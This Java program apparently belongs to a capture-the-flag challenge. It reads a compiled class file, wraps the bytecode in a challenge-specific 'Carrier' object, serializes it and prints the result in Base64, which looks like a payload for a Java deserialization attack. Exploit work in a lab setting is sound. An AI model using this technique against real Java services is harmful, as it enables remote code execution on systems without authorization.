import java.io.*;
import java.nio.file.*;
import java.util.Base64;
import ctf.blueshark.book.Carrier;

public class MakeReflect {
  public static void main(String[] args) throws Exception {
    byte[] code = Files.readAllBytes(Paths.get("reflect/Rf.class"));
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    try (ObjectOutputStream o = new ObjectOutputStream(bos)) {
      o.writeObject(new Carrier(code));
    }
    System.out.print(Base64.getEncoder().encodeToString(bos.toByteArray()));
  }
}
